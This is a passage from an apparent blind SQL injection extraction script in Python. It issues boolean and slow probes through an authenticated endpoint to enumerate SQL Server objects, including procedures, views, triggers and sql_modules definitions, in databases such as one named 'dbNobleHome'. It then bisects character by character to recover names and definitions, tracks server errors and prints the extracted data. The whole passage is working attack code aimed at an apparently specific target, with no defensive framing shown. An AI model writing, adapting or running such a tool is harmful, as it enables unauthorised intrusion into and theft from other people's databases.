                        known.update(hh['oids'])
        if known:
            oid = max(known)
            for kk, hh in list(state['hits'].items()):
                if hh.get('db') != 'dbNobleHome' or hh.get('done') or oid in hh.get('oids', []):
                    continue
                if kk in xn['res']:
                    continue
                r = probe_bool(p_param_at_oid('dbNobleHome', oid, hh['kw']),
                               'xc_%s_%d' % (hh['kw'], oid))
                xn['res'][kk] = 'E' if r is None else bool(r)
                if r:
                    hh.setdefault('oids', []).append(oid)
                    hh['same_oid'] = oid
                    hh['done'] = True
                    state['objs'].setdefault('dbNobleHome|%d' % oid,
                                             new_obj('dbNobleHome', oid, hh['kw'], 'param'))
                save_state()
                return True
        xn['done'] = True
        save_state()
        return True

    # 2) hits bisection (params)
    for k in list(state['hits'].keys()):
        h = state['hits'][k]
        if h.get('done'):
            continue
        if do_bisect(h, 'param'):
            return True

    # 2b) quick pass: type + defkw over all objs (light) before heavy name/def work
    qp = state.setdefault('qpass', {'done': False})
    if not qp.get('done'):
        for kk in list(state['objs'].keys()):
            oo = state['objs'][kk]
            if oo.get('kind') is None:
                for cat in ['procedures', 'views', 'triggers']:
                    if cat in oo['type']:
                        continue
                    r = probe_bool(p_type(oo['db'], oo['oid'], cat),
                                   'qp_ty_%s_%d_%s' % (oo['db'][:10], oo['oid'], cat[:4]))
                    oo['type'][cat] = 'E' if r is None else bool(r)
                    if r:
                        oo['kind'] = cat
                    save_state()
                    return True
                oo['kind'] = 'other'
                save_state()
                continue
            if oo['kind'] == 'procedures' and len(oo['defkw']) < len(DEFKW):
                for kw in DEFKW:
                    if kw in oo['defkw']:
                        continue
                    r = probe_bool(p_defkw(oo['db'], oo['oid'], kw),
                                   'qp_dk_%s_%d_%s' % (oo['db'][:8], oo['oid'], kw))
                    oo['defkw'][kw] = 'E' if r is None else bool(r)
                    save_state()
                    return True
        qp['done'] = True
        save_state()
        return True

    # 2c) object names first (onode) for all objs
    for k in list(state['objs'].keys()):
        o = state['objs'][k]
        if o.get('done') or o['onode'].get('done'):
            continue
        if onode_step(o):
            return True
        save_state()

    # 3) objects for params hits
    for k in list(state['objs'].keys()):
        o = state['objs'][k]
        if o.get('done'):
            continue
        if obj_step(o):
            return True
        save_state()
        return True

    # 4) sql_modules definition sweep (slow)
    sq = state['sqsweep']
    if not sq['done']:
        global SLOW_N
        for db in DBs:
            for kw in KWS:
                k = db + '|' + kw
                if k in sq['res']:
                    continue
                if SLOW_N >= SLOW_CAP or time.time() - T0 > MAXSEC - 22:
                    print('SLOW_STOP n=%d slow=%d t=%d' % (N, SLOW_N, int(time.time() - T0)))
                    raise StopRun('SLOWCAP')
                r = probe_bool(p_sq(db, kw), 'sq_%s_%s' % (db[:13], kw))
                SLOW_N += 1
                if r is None:
                    sq['res'][k] = 'E'
                else:
                    sq['res'][k] = bool(r)
                    if r:
                        state['sqhits'].setdefault(k, {'db': db, 'kw': kw, 'bis': new_bis(),
                                                       'oids': [], 'done': False})
                save_state()
                return True
        sq['done'] = True
        save_state()
        return True

    # 5) sqhits bisection
    for k in list(state['sqhits'].keys()):
        h = state['sqhits'][k]
        if h.get('done'):
            continue
        if do_bisect(h, 'sql'):
            return True

    # 6) sqobjs
    for k in list(state['sqobjs'].keys()):
        o = state['sqobjs'][k]
        if o.get('done'):
            continue
        if obj_step(o):
            return True
        save_state()
        return True

    state['finished'] = True
    save_state()
    return False


access = get_token()
if not access:
    print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('DONE')
    sys.exit(0)

try:
    while True:
        if N >= BUDGET or time.time() - T0 > MAXSEC:
            print('BUDGET_STOP n=%d t=%d' % (N, int(time.time() - T0)))
            break
        if not advance():
            break
except StopRun as e:
    print('STOPRUN %s n=%d t=%d' % (e.reason, N, int(time.time() - T0)))


def _objs_summary(objs):
    out = {}
    for k, o in objs.items():
        d = dict(o)
        on = d.get('onode') or {}
        d['onode'] = {kk: on.get(kk) for kk in ['len', 'pos', 'prefix', 'name', 'verify', 'done']}
        pn = d.get('pnode') or {}
        d['pnode'] = {kk: pn.get(kk) for kk in ['len', 'pos', 'prefix', 'name', 'verify', 'done', 'after']}
        dp = d.get('dp') or {}
        d['dp'] = {kk: dp.get(kk) for kk in ['len', 'pos', 'raw', 'done', 'started']}
        out[k] = d
    return out


print('SUMMARY_RUN_SEQ %d n=%d slow=%d t=%d' % (RUN_SEQ, N, SLOW_N, int(time.time() - T0)))
print('GATE ' + json.dumps(state.get('gate')))
print('PSWEEP ' + json.dumps({'done': state['psweep'].get('done'),
                              'res': state['psweep'].get('res', {})})[:4000])
print('HITS ' + json.dumps({k: {kk: vv for kk, vv in v.items() if kk != 'bis'}
                            for k, v in state.get('hits', {}).items()})[:2000])
print('OBJS ' + json.dumps(_objs_summary(state.get('objs', {})))[:8000])
print('SQS ' + json.dumps(state.get('sqsweep', {}))[:3000])
print('SQHITS ' + json.dumps({k: {kk: vv for kk, vv in v.items() if kk != 'bis'}
                              for k, v in state.get('sqhits', {}).items()})[:2000])
print('SQOBJS ' + json.dumps(_objs_summary(state.get('sqobjs', {})))[:6000])
print('ERR500_N %d' % len(state.get('err500', [])))
print('FINISHED %s' % state.get('finished'))
print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'ok': True, 'n': N, 'slow': SLOW_N,
                                  't': int(time.time() - T0), 'finished': state.get('finished')}))
print('DONE')
